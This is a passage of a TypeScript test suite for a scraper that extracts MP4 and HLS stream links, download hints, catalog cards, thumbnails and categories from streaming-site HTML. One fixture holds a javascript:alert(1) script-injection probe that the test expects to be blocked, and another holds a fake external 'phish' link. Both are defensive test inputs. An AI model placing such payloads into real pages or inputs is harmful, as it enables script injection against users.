  assert.equal(isMp4VideoUrlOrFile('https://cdn.example.org/movie.mp4?token=abc'), true);
  assert.equal(isMp4VideoUrlOrFile('https://cdn.example.org/get?id=10', 'video/mp4', ''), true);
  assert.equal(isMp4VideoUrlOrFile('https://cdn.example.org/get?id=11', 'application/octet-stream', 'sample_hd.mp4'), true);

  assert.equal(isMp4VideoUrlOrFile('https://cdn.example.org/movie.mov'), false);
  assert.equal(isMp4VideoUrlOrFile('https://cdn.example.org/movie.m4v'), false);
  assert.equal(isMp4VideoUrlOrFile('https://cdn.example.org/movie.ogv'), false);
  assert.equal(isMp4VideoUrlOrFile('https://cdn.example.org/movie.webm'), false);
  assert.equal(isMp4VideoUrlOrFile('https://cdn.example.org/movie.mkv'), false);
  assert.equal(isMp4VideoUrlOrFile('https://cdn.example.org/song.mp3'), false);
  assert.equal(isMp4VideoUrlOrFile('https://cdn.example.org/song.ogg', 'audio/ogg'), false);
  assert.equal(isMp4VideoUrlOrFile('https://cdn.example.org/archive.zip'), false);
  assert.equal(isMp4VideoUrlOrFile('https://cdn.example.org/guide.pdf'), false);
  assert.equal(isMp4VideoUrlOrFile('https://cdn.example.org/get?id=12', 'video/quicktime', 'clip.mov'), false);
});

test('hasDownloadSymbolOrHint detects words, Unicode arrows, emojis, icon classes, and aria labels', () => {
  assert.equal(hasDownloadSymbolOrHint('<a href="/get/1">⬇</a>', '⬇', '/get/1'), true);
  assert.equal(hasDownloadSymbolOrHint('<a href="/get/2">↓</a>', '↓', '/get/2'), true);
  assert.equal(hasDownloadSymbolOrHint('<a href="/get/3">📥</a>', '📥', '/get/3'), true);
  assert.equal(hasDownloadSymbolOrHint('<a href="/get/4"><i class="fa fa-download"></i></a>', '', '/get/4'), true);
  assert.equal(hasDownloadSymbolOrHint('<a href="/get/5"><i class="bi bi-download"></i></a>', '', '/get/5'), true);
  assert.equal(hasDownloadSymbolOrHint('<a href="/get/6"><span>file_download</span></a>', 'file_download', '/get/6'), true);
  assert.equal(hasDownloadSymbolOrHint('<a href="/get/7" aria-label="Download MP4"></a>', '', '/get/7'), true);
  assert.equal(hasDownloadSymbolOrHint('<a href="/get/8" download></a>', '', '/get/8'), true);

  assert.equal(hasDownloadSymbolOrHint('<a href="/about">About Us</a>', 'About Us', '/about'), false);
  assert.equal(hasDownloadSymbolOrHint('<a href="/contact">Contact</a>', 'Contact', '/contact'), false);
});

test('extractCatalogContentItems extracts visible content titles and previews while skipping nav/logos', () => {
  const html = `
    <html>
      <body>
        <nav>
          <a href="/home">Home</a>
          <a href="/about"><img src="/images/site-logo.png" alt="Logo" /> About</a>
        </nav>
        <div class="grid">
          <a href="/movies/sintel-full">
            <img src="https://cdn.example.org/posters/sintel.jpg" alt="Sintel" />
            <h3>Sintel (2010) 1080p</h3>
            <span class="duration">14:48</span>
          </a>
          <a href="/movies/spring-short">
            <img src="/posters/spring.webp" alt="Spring" />
            <h4>Spring Short Film</h4>
          </a>
        </div>
      </body>
    </html>
  `;

  const items = extractCatalogContentItems(html, 'https://movies.example.org/');
  assert.equal(items.length, 2);
  assert.equal(items[0].sourceKind, 'catalog');
  assert.equal(items[0].title, 'Sintel (2010) 1080p');
  assert.equal(items[0].thumbnail, 'https://cdn.example.org/posters/sintel.jpg');
  assert.equal(items[0].detailPageUrl, 'https://movies.example.org/movies/sintel-full');
  assert.equal(items[1].title, 'Spring Short Film');
  assert.equal(items[1].thumbnail, 'https://movies.example.org/posters/spring.webp');
});

test('extractMediaFromHtml with mp4Only + includeCatalog keeps MP4, embeds, and titles while dropping non-MP4 files', () => {
  const html = `
    <html>
      <head><title>Cinema Hub</title></head>
      <body>
        <a href="/files/feature.mp4">⬇</a>
        <a href="/files/feature.mov">Download MOV</a>
        <a href="/files/feature.webm">Download WebM</a>
        <a href="/files/soundtrack.mp3">Download MP3</a>
        <a href="/files/bundle.zip">Download ZIP</a>
        <iframe src="https://www.youtube.com/embed/dQw4w9WgXcQ" title="Official Trailer"></iframe>
        <a href="/watch/blender-hero">
          <img src="https://cdn.example.org/thumbs/hero.jpg" alt="Blender Hero" />
          <h3>Blender Hero Episode 1</h3>
        </a>
      </body>
    </html>
  `;

  const items = extractMediaFromHtml(html, 'https://cinema.example.org/', {
    mp4Only: true,
    includeCatalog: true,
  });

  const mp4 = items.find((i) => i.streamUrl.endsWith('/files/feature.mp4'));
  assert.ok(mp4, 'should keep .mp4 download link detected by symbol');
  assert.equal(mp4.format, 'mp4');
  assert.equal(mp4.hasDownloadHint, true);

  assert.equal(items.some((i) => i.streamUrl.endsWith('.mov')), false, 'should drop .mov');
  assert.equal(items.some((i) => i.streamUrl.endsWith('.webm')), false, 'should drop .webm');
  assert.equal(items.some((i) => i.streamUrl.endsWith('.mp3')), false, 'should drop .mp3');
  assert.equal(items.some((i) => i.streamUrl.endsWith('.zip')), false, 'should drop .zip');

  const embed = items.find((i) => i.sourceKind === 'online-player');
  assert.ok(embed, 'should keep embedded streaming player');

  const catalog = items.find((i) => i.sourceKind === 'catalog');
  assert.ok(catalog, 'should keep catalog title preview card');
  assert.equal(catalog.title, 'Blender Hero Episode 1');

  const links = discoverCrawlLinks(
    `<a href="/get/42"><i class="fa fa-download"></i></a><a href="/dl/7">⬇</a><a href="/about">About</a>`,
    'https://cinema.example.org/'
  );
  assert.ok(links.downloadLinks.includes('https://cinema.example.org/get/42'));
  assert.ok(links.downloadLinks.includes('https://cinema.example.org/dl/7'));
  assert.equal(links.downloadLinks.includes('https://cinema.example.org/about'), false);
});

// -------------------------------------------------------------
// Test Suite 13: Website Category-Wise OTT Discovery & Grouping
// -------------------------------------------------------------
test('normalizeCategoryName and inferCategoryFromUrl clean category labels and filter junk', () => {
  assert.equal(normalizeCategoryName('Action Movies (42)'), 'Action Movies');
  assert.equal(normalizeCategoryName('Category: Sci-Fi [12]'), 'Sci-Fi');
  assert.equal(normalizeCategoryName('Home'), '');
  assert.equal(normalizeCategoryName('Login'), '');
  assert.equal(normalizeCategoryName('Privacy Policy'), '');
  assert.equal(normalizeCategoryName('123'), '');
  assert.equal(normalizeCategoryName('Newer Entries &raquo;'), '');
  assert.equal(normalizeCategoryName('LICENSED AS:'), '');
  assert.equal(normalizeCategoryName('Uncategorized'), '');

  assert.equal(inferCategoryFromUrl('https://ott.example.org/category/tamil-dubbed/'), 'Tamil Dubbed');
  assert.equal(inferCategoryFromUrl('https://ott.example.org/genre/sci-fi'), 'Sci Fi');
  assert.equal(inferCategoryFromUrl('https://ott.example.org/browse/documentaries/page/2/'), 'Documentaries');
  assert.equal(inferCategoryFromUrl('https://ott.example.org/about/'), undefined);
});

test('extractSiteCategories discovers nav menus and taxonomy URLs while enforcing same-origin', () => {
  const html = `
    <html>
      <body>
        <nav class="main-nav">
          <a href="/">Home</a>
          <a href="/category/action/">Action</a>
          <a href="/category/action/">Newer Entries &raquo;</a>
          <a href="/category/comedy/">Comedy (18)</a>
          <a href="/genre/thriller/">Thriller</a>
          <a href="/category/uncategorized/">Uncategorized</a>
          <a href="/about/">About Us</a>
          <a href="https://evil.example.net/category/phish/">External</a>
        </nav>
        <div class="sidebar">
          <a href="/shows/anime/">Anime</a>
          <a href="/movies/trailer.ogg">Ogg file</a>
          <a href="/movies/sample.mp4">MP4 file</a>
        </div>
      </body>
    </html>
  `;
  const cats = extractSiteCategories(html, 'https://ott.example.org/');
  const names = cats.map((c) => c.name);
  assert.ok(names.includes('Action'));
  assert.ok(names.includes('Comedy'));
  assert.ok(names.includes('Thriller'));
  assert.ok(names.includes('Anime'));
  assert.equal(names.includes('Home'), false);
  assert.equal(names.includes('About Us'), false);
  assert.equal(names.includes('External'), false);
  assert.equal(names.includes('Uncategorized'), false);
  assert.equal(names.includes('Ogg file'), false);
  assert.equal(names.includes('MP4 file'), false);
  assert.equal(names.some((n) => /newer entries/i.test(n)), false);

  const links = discoverCrawlLinks(html, 'https://ott.example.org/');
  assert.ok(links.categoryLinks.includes('https://ott.example.org/category/action/'));
  assert.ok(links.categoryLinks.includes('https://ott.example.org/genre/thriller/'));
});

test('extractMediaFromHtml tags catalog items with their section heading siteCategory', () => {
  const html = `
    <html>
      <body>
        <section>
          <h2>Trending Now</h2>
          <a href="/watch/neon-runner">
            <img src="https://cdn.example.org/neon.jpg" alt="Neon Runner" />
            <h3>Neon Runner</h3>
          </a>
        </section>
        <section>
          <h2>Classic Documentaries</h2>
          <a href="/watch/deep-ocean">
            <img src="https://cdn.example.org/ocean.jpg" alt="Deep Ocean" />
            <h3>Deep Ocean</h3>
          </a>
        </section>
      </body>
    </html>
  `;

  const items = extractMediaFromHtml(html, 'https://ott.example.org/', {
    mp4Only: true,
    includeCatalog: true,
  });
  const neon = items.find((i) => i.title === 'Neon Runner');
  const ocean = items.find((i) => i.title === 'Deep Ocean');
  assert.ok(neon);
  assert.ok(ocean);
  assert.equal(neon.siteCategory, 'Trending Now');
  assert.equal(ocean.siteCategory, 'Classic Documentaries');
});

test('extractMediaFromHtml securely extracts previewVideoUrl clips and blocks unsafe/non-video preview URLs', () => {
  const html = `
    <html>
      <head>
        <script type="application/ld+json">
          {
            "@context": "https://schema.org",
            "@type": "VideoObject",
            "name": "Galaxy Trailer",
            "contentUrl": "https://cdn.ott.example.org/galaxy_1080p.mp4",
            "thumbnailUrl": "https://cdn.ott.example.org/galaxy.jpg",
            "trailer": {
              "@type": "VideoObject",
              "contentUrl": "https://cdn.ott.example.org/galaxy_teaser.mp4"
            }
          }
        </script>
      </head>
      <body>
        <a href="/watch/attr-preview" data-preview="https://cdn.ott.example.org/previews/attr.mp4">
          <img src="https://cdn.ott.example.org/attr.jpg" alt="Attr Preview" />
          <h3>Attr Preview</h3>
        </a>
        <a href="/watch/nested-preview">
          <img src="https://cdn.ott.example.org/nested.jpg" alt="Nested Preview" />
          <video muted loop>
            <source src="/clips/nested_preview.webm" type="video/webm" />
            <source src="/clips/nested_preview.mp4" type="video/mp4" />
          </video>
          <h3>Nested Preview</h3>
        </a>
        <a href="/watch/bad-js-preview" data-preview="javascript:alert(1)">
          <img src="https://cdn.ott.example.org/bad1.jpg" alt="Bad JS" />
          <h3>Bad JS</h3>
        </a>
        <a href="/watch/bad-html-preview" data-hover-video="https://cdn.ott.example.org/not-a-video.html">
          <img src="https://cdn.ott.example.org/bad2.jpg" alt="Bad HTML" />
          <h3>Bad HTML</h3>
        </a>
      </body>
    </html>
  `;

  const items = extractMediaFromHtml(html, 'https://ott.example.org/', {
    mp4Only: true,
    includeCatalog: true,
  });

  const attrItem = items.find((i) => i.title === 'Attr Preview');
  const nestedItem = items.find((i) => i.title === 'Nested Preview');
  const jsonLdItem = items.find((i) => i.title === 'Galaxy Trailer');
  const badJsItem = items.find((i) => i.title === 'Bad JS');
  const badHtmlItem = items.find((i) => i.title === 'Bad HTML');

  assert.ok(attrItem);
  assert.equal(attrItem.previewVideoUrl, 'https://cdn.ott.example.org/previews/attr.mp4');
  assert.ok(nestedItem);
  assert.equal(nestedItem.previewVideoUrl, 'https://ott.example.org/clips/nested_preview.mp4');
  assert.ok(jsonLdItem);
  assert.equal(jsonLdItem.previewVideoUrl, 'https://cdn.ott.example.org/galaxy_teaser.mp4');
  assert.ok(badJsItem);
  assert.equal(badJsItem.previewVideoUrl, undefined);
  assert.ok(badHtmlItem);
  assert.equal(badHtmlItem.previewVideoUrl, undefined);
});

test('extractCatalogContentItems recovers lazy-loaded thumbnails, background-image posters, and sibling anchor titles/previews', () => {
  const html = `
    <html>
      <body>
        <article class="video-card" data-preview="https://cdn.example.org/previews/lazy-clip.mp4">
          <a href="/watch/lazy-film">
            <img src="data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7" data-src="https://cdn.example.org/posters/lazy-film.jpg" alt="" />
          </a>
          <div class="card-body">
            <h3><a href="/watch/lazy-film">Lazy Loaded Cinema</a></h3>
            <span class="duration">08:15</span>
          </div>
        </article>
        <div class="movie-item">
          <a href="/watch/bg-poster">
            <div class="poster" style="background-image: url('/thumbs/bg-poster.webp')"></div>
            <h4>Background Poster Movie</h4>
          </a>
        </div>
        <div class="video-item">
          <a href="/watch/srcset-film">
            <picture>
              <source srcset="https://cdn.example.org/thumbs/srcset-720.jpg 720w, https://cdn.example.org/thumbs/srcset-1080.jpg 1080w" />
              <img src="/images/placeholder.png" alt="Srcset Movie" />
            </picture>
            <h4>Srcset Film Title</h4>
          </a>
        </div>
      </body>
    </html>
  `;

  const items = extractCatalogContentItems(html, 'https://stream.example.org/');
  const lazyItem = items.find((i) => i.title === 'Lazy Loaded Cinema');
  const bgItem = items.find((i) => i.title === 'Background Poster Movie');
  const srcsetItem = items.find((i) => i.title === 'Srcset Film Title');

  assert.ok(lazyItem, 'should merge sibling image anchor and heading anchor');
  assert.equal(lazyItem.thumbnail, 'https://cdn.example.org/posters/lazy-film.jpg');
  assert.equal(lazyItem.previewVideoUrl, 'https://cdn.example.org/previews/lazy-clip.mp4');
  assert.equal(lazyItem.duration, 495);

  assert.ok(bgItem, 'should extract inline background-image poster');
  assert.equal(bgItem.thumbnail, 'https://stream.example.org/thumbs/bg-poster.webp');

  assert.ok(srcsetItem, 'should bypass placeholder img src and pick picture/srcset URL');
  assert.equal(srcsetItem.thumbnail, 'https://cdn.example.org/thumbs/srcset-720.jpg');
});

test('extractSiteCategories discovers query-param playlists, select dropdowns, heading links, and JSON-LD playlists', () => {
  const html = `
    <html>
      <head>
        <script type="application/ld+json">
          {
            "@context": "https://schema.org",
            "@type": "ItemList",
            "name": "Editor Picks Playlist",
            "url": "/playlist/editor-picks"
          }
        </script>
      </head>
      <body>
        <section>
          <h2><a href="/playlist/weekend-mix">Weekend Mix</a> <a href="/playlist/weekend-mix">View All</a></h2>
        </section>
        <select name="playlist" aria-label="Filter playlist">
          <option value="">All</option>
          <option value="/watch?playlist=retro-classics">Retro Classics</option>
        </select>
        <a href="/videos?cat=tamil-hd">Tamil HD</a>
      </body>
    </html>
  `;

  const cats = extractSiteCategories(html, 'https://ott.example.org/');
  const names = cats.map((c) => c.name);
  assert.ok(names.includes('Editor Picks Playlist'));
  assert.ok(names.includes('Weekend Mix'));
  assert.ok(names.includes('Retro Classics'));
  assert.ok(names.includes('Tamil HD'));
});

// -------------------------------------------------------------
// Test Suite 14: Strict Separation of Page Links, Category Links, Video Titles & Play Links
// -------------------------------------------------------------
test('classifyExtractedLink clearly separates page-link, category-link, video-title, and play-link', () => {
  assert.equal(classifyExtractedLink('https://ott.example.org/videos?page=2', { baseUrl: 'https://ott.example.org/videos/' }), 'page-link');
  assert.equal(classifyExtractedLink('https://ott.example.org/videos/page/3/', { baseUrl: 'https://ott.example.org/videos/' }), 'page-link');
  assert.equal(classifyExtractedLink('https://ott.example.org/videos/2/', { baseUrl: 'https://ott.example.org/videos/', linkText: '2' }), 'page-link');
  assert.equal(classifyExtractedLink('https://ott.example.org/next-videos', { baseUrl: 'https://ott.example.org/', linkText: 'Next »', relAttr: 'next' }), 'page-link');
  assert.equal(classifyExtractedLink('https://ott.example.org/tamil', { baseUrl: 'https://ott.example.org/', linkText: 'Tamil Movies - Page 2' }), 'page-link');

  assert.equal(classifyExtractedLink('https://ott.example.org/videos/category/action/', { baseUrl: 'https://ott.example.org/' }), 'category-link');
  assert.equal(classifyExtractedLink('https://ott.example.org/movies/genre/comedy/', { baseUrl: 'https://ott.example.org/' }), 'category-link');
  assert.equal(classifyExtractedLink('https://ott.example.org/all-videos/', { baseUrl: 'https://ott.example.org/' }), 'category-link');

  assert.equal(classifyExtractedLink('https://cdn.example.org/movie_1080p.mp4', { baseUrl: 'https://ott.example.org/' }), 'play-link');
  assert.equal(classifyExtractedLink('https://ott.example.org/dl/55', { baseUrl: 'https://ott.example.org/', linkText: '⬇ Download MP4' }), 'play-link');

  assert.equal(classifyExtractedLink('https://ott.example.org/watch/98765', { baseUrl: 'https://ott.example.org/videos/', linkText: 'Ocean Odyssey Full Movie', hasCardMedia: true }), 'video-title');
  assert.equal(classifyExtractedLink('https://ott.example.org/movies/alpine-peak', { baseUrl: 'https://ott.example.org/', linkText: 'Alpine Peak 4K', hasCardMedia: true }), 'video-title');
});

test('extractCatalogContentItems and discoverCrawlLinks never convert pagination or category links into video titles', () => {
  const html = `
    <html>
      <body>
        <section>
          <h2>Action Movies</h2>
          <div class="video-grid">
            <article class="video-card" data-preview="https://cdn.ott.example.org/previews/skyline.mp4">
              <a href="/watch/skyline-2026">
                <img src="https://cdn.ott.example.org/posters/skyline.jpg" alt="Skyline Runner" />
                <h3>Skyline Runner</h3>
              </a>
            </article>
            <article class="video-card">
              <a href="/watch/98765">
                <img src="https://cdn.ott.example.org/posters/ocean.jpg" alt="Deep Ocean Documentary" />
                <h3>Deep Ocean Documentary</h3>
              </a>
            </article>
            <article class="video-card">
              <a href="/videos/category/tamil-action/">
                <img src="https://cdn.ott.example.org/posters/cat.jpg" alt="Tamil Action" />
                <h3>Tamil Action Movies</h3>
              </a>
            </article>
            <article class="video-card">
              <a href="/movies/genre/sci-fi/">
                <img src="https://cdn.ott.example.org/posters/scifi.jpg" alt="Sci-Fi Genre" />
                <h3>Sci-Fi Genre</h3>
              </a>
            </article>
          </div>
          <div class="pagination">
            <a class="page-link" href="/videos?page=1">1</a>
            <a class="page-link" href="/videos?page=2"><img src="/img/next.png" alt="Page 2" /><h3>Page 2</h3></a>
            <a class="page-link" href="/videos/page/3/">Next »</a>
            <a class="page-link" href="/videos/4/"><img src="/img/p4.jpg" alt="4" /><span>4</span></a>
            <a class="page-link" href="/videos/load-batch">Load More Videos</a>
            <a class="page-link" href="/videos/batch-two">Action Movies - Page 2</a>
          </div>
          <article class="video-card">
            <a href="/watch/after-pagination">
              <img src="https://cdn.ott.example.org/posters/after.jpg" alt="After Pagination" />
              <h3>After Pagination Film</h3>
            </a>
          </article>
        </section>
      </body>
    </html>
  `;

  const catalog = extractCatalogContentItems(html, 'https://ott.example.org/videos/');
  const titles = catalog.map((c) => c.title);

  assert.deepEqual(titles, ['Skyline Runner', 'Deep Ocean Documentary', 'After Pagination Film']);
  assert.equal(catalog.some((c) => /page\s*\d|next|load more|tamil action|sci-fi genre/i.test(c.title || '')), false);

  const visited = new Set<string>();
  const links = discoverCrawlLinks(html, 'https://ott.example.org/videos/', visited);
  assert.ok(links.paginationLinks.includes('https://ott.example.org/videos?page=2'));
  assert.ok(links.paginationLinks.includes('https://ott.example.org/videos/page/3/'));
  assert.ok(links.paginationLinks.includes('https://ott.example.org/videos/4/'));
  assert.ok(links.categoryLinks.includes('https://ott.example.org/videos/category/tamil-action/'));
  assert.ok(links.categoryLinks.includes('https://ott.example.org/movies/genre/sci-fi/'));
  assert.ok(links.detailLinks.includes('https://ott.example.org/watch/skyline-2026'));
  assert.ok(links.detailLinks.includes('https://ott.example.org/watch/98765'));
  assert.ok(links.detailLinks.includes('https://ott.example.org/watch/after-pagination'));
});

test('extractCatalogContentItems attaches 50/50 thumbnails across eager, lazy-data, noscript, css-bg, reverse-sibling, and JSON-LD cards without leaking listing og:image', () => {
  const cards: string[] = [];

  // Cards 1-3: Standard eager <img src>
  for (let i = 1; i <= 3; i++) {
    cards.push(`
      <article class="video-card">
        <a href="/watch/vid-${i}">
          <img src="https://cdn.streamhub.org/thumbs/thumb-${i}.jpg" alt="Action Video ${i}" />
          <h3>Action Video ${i}</h3>
        </a>
      </article>
    `);
  }

  // Cards 4-15: Placeholder data:image/gif or lazy data-* attributes + overlay <span class="icon">
  for (let i = 4; i <= 15; i++) {
    const attrName = i % 3 === 0 ? 'data-thumb-url' : i % 2 === 0 ? 'data-src-webp' : 'data-src';
    cards.push(`
      <div class="group relative overflow-hidden">
        <a href="/watch/vid-${i}">
          <img src="data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7" ${attrName}="https://cdn.streamhub.org/thumbs/thumb-${i}.webp" alt="Sci-Fi Video ${i}" />
          <span class="icon play-overlay"><svg></svg></span>
        </a>
        <div><a href="/watch/vid-${i}">Sci-Fi Video ${i}</a></div>
      </div>
    `);
  }

  // Cards 16-25: Lazy <noscript> fallback poster images inside plain <li> wrappers
  for (let i = 16; i <= 25; i++) {
    cards.push(`
      <li class="item-tile">
        <a href="/watch/vid-${i}">
          <img src="/assets/blank-placeholder.png" />
          <noscript><img src="https://cdn.streamhub.org/thumbs/thumb-${i}.jpg" alt="Drama Video ${i}" /></noscript>
          <span>Drama Video ${i}</span>
        </a>
      </li>
    `);
  }

  // Cards 26-35: CSS inline background: url(...) on nested plain Tailwind divs
  for (let i = 26; i <= 35; i++) {
    cards.push(`
      <div class="flex flex-col gap-2">
        <div class="aspect-video w-full" style="background: url('https://cdn.streamhub.org/thumbs/thumb-${i}.jpg') center/cover no-repeat">
          <a href="/watch/vid-${i}">&nbsp;</a>
        </div>
        <div class="px-1">
          <h3><a href="/watch/vid-${i}">Thriller Video ${i}</a></h3>
        </div>
      </div>
    `);
  }

  // Cards 36-45: Title anchor appears BEFORE sibling thumbnail anchor inside plain card container
  for (let i = 36; i <= 45; i++) {
    cards.push(`
      <div class="rounded border">
        <div class="title-wrap"><h3><a href="/watch/vid-${i}">Documentary Video ${i}</a></h3></div>
        <a href="/watch/vid-${i}">
          <img data-img="https://cdn.streamhub.org/thumbs/thumb-${i}.jpg" alt="Documentary Video ${i}" />
        </a>
      </div>
    `);
  }

  // Cards 46-50: Text-only cards enriched via JSON-LD ItemList
  const jsonLdItems: Array<Record<string, unknown>> = [];
  for (let i = 46; i <= 50; i++) {
    cards.push(`
      <div class="text-only-row">
        <a href="/watch/vid-${i}">Special Documentary ${i}</a>
      </div>
    `);
    jsonLdItems.push({
      '@type': 'VideoObject',
      url: `https://streamhub.org/watch/vid-${i}`,
      name: `Special Documentary ${i}`,
      thumbnailUrl: `https://cdn.streamhub.org/thumbs/thumb-${i}.jpg`,
      duration: 'PT12M30S',
    });
  }

  const html = `
    <html>
      <head>
        <meta property="og:image" content="https://cdn.streamhub.org/site-banner-generic.jpg" />
        <script type="application/ld+json">${JSON.stringify({
          '@context': 'https://schema.org',
          '@type': 'ItemList',
          itemListElement: jsonLdItems,
        })}</script>
      </head>
      <body>
        <section>
          <h2>Featured Library</h2>
          ${cards.join('\n')}
        </section>
      </body>
    </html>
  `;

  const extracted = extractMediaFromHtml(html, 'https://streamhub.org/videos/', {
    mp4Only: false,
    includeCatalog: true,
  });

  assert.equal(extracted.length, 50);
  for (let i = 1; i <= 50; i++) {
    const match = extracted.find((item) => item.streamUrl === `https://streamhub.org/watch/vid-${i}`);
    assert.ok(match, `Missing extracted item #${i}`);
    assert.ok(match.thumbnail, `Missing thumbnail on item #${i}`);
    assert.notEqual(
      match.thumbnail,
      'https://cdn.streamhub.org/site-banner-generic.jpg',
      `Item #${i} leaked listing-page og:image`
    );
    assert.ok(
      match.thumbnail.includes(`thumb-${i}.`),
      `Item #${i} received wrong thumbnail: ${match.thumbnail}`
    );
  }
});

test('extractPageVisualMetadata retrieves detail-page poster, preview clip, and description', () => {
  const detailHtml = `
    <html>
      <head>
        <meta property="og:title" content="Deep Reef 4K" />
        <meta property="og:image" content="https://cdn.streamhub.org/posters/deep-reef.jpg" />
        <meta property="og:description" content="Explore coral reefs in ultra HD." />
      </head>
      <body>
        <div class="player-shell" data-preview="https://cdn.streamhub.org/previews/deep-reef.mp4"></div>
      </body>
    </html>
  `;

  const meta = extractPageVisualMetadata(detailHtml, 'https://streamhub.org/watch/deep-reef');
  assert.equal(meta.thumbnail, 'https://cdn.streamhub.org/posters/deep-reef.jpg');
  assert.equal(meta.previewVideoUrl, 'https://cdn.streamhub.org/previews/deep-reef.mp4');
  assert.equal(meta.description, 'Explore coral reefs in ultra HD.');
});

test('extractMediaFromHtml extracts custom <video-player content-src> HLS streams and excludes channel/program hubs from catalog cards', () => {
  const playerHtml = `
    <html>
      <head><title>Embed Stream</title></head>
      <body>
        <video-player
          autoplay
          playsinline
          content-src="https://vz-8cf4325c.b-cdn.net/535232ab/playlist.m3u8"
          cast-src="https://vz-8cf4325c.b-cdn.net/535232ab/playlist.m3u8"
          poster="https://vz-8cf4325c.b-cdn.net/535232ab/thumbnail.jpg"
        ></video-player>
      </body>
    </html>
  `;
  const extracted = extractMediaFromHtml(playerHtml, 'https://player.mediadelivery.net/embed/74500/535232ab', {
    mp4Only: true,
    includeCatalog: false,
  });
  const hlsItem = extracted.find((i) => i.streamUrl === 'https://vz-8cf4325c.b-cdn.net/535232ab/playlist.m3u8');
  assert.ok(hlsItem, 'should extract <video-player content-src> HLS stream even in MP4-only mode');
  assert.equal(hlsItem.format, 'hls');
  assert.equal(hlsItem.playMode, 'direct');

  const listingHtml = `
    <html>
      <head><title>Moondru Mudichu - Sun TV Serial</title></head>
      <body>
        <div class="breadcrumbs"><a href="/sun-tv/">Sun TV</a> &raquo; <a href="/sun-tv-programs/">Sun Tv Programs</a></div>
        <h1>Moondru Mudichu</h1>
        <article class="featured">
          <a href="/sun-tv/sun-tv-serial/moondru-mudichu/moondru-mudichu-19-12-2026-sun-tv-serial/">
            <img src="https://media.example.org/thumbs/mm-19.jpg" alt="Moondru Mudichu 19-12-2026" />
            <h3>Moondru Mudichu | 19-12-2026 | Sun Tv Serial</h3>
          </a>
        </article>
        <a href="/bigg-boss-voting/">Vote Now</a>
        <h2>Latest Episodes</h2>
        <article class="post">
          <a href="/sun-tv/sun-tv-serial/moondru-mudichu/moondru-mudichu-18-12-2026-sun-tv-serial/">
            <img src="https://media.example.org/thumbs/mm-18.jpg" alt="Moondru Mudichu 18-12-2026" />
            <h3>Moondru Mudichu | 18-12-2026 | Sun Tv Serial</h3>
          </a>
        </article>
      </body>
    </html>
  `;
  const catalog = extractCatalogContentItems(listingHtml, 'https://serial.example.org/sun-tv/sun-tv-serial/moondru-mudichu/');
  const titles = catalog.map((c) => c.title);
  assert.equal(titles.includes('Sun TV'), false);
  assert.equal(titles.includes('Sun Tv Programs'), false);
  assert.equal(titles.includes('Vote Now'), false);
  assert.equal(catalog.length, 2);
  assert.equal(catalog[0].siteCategory, 'Moondru Mudichu');
  assert.equal(catalog[1].siteCategory, 'Latest Episodes');
});


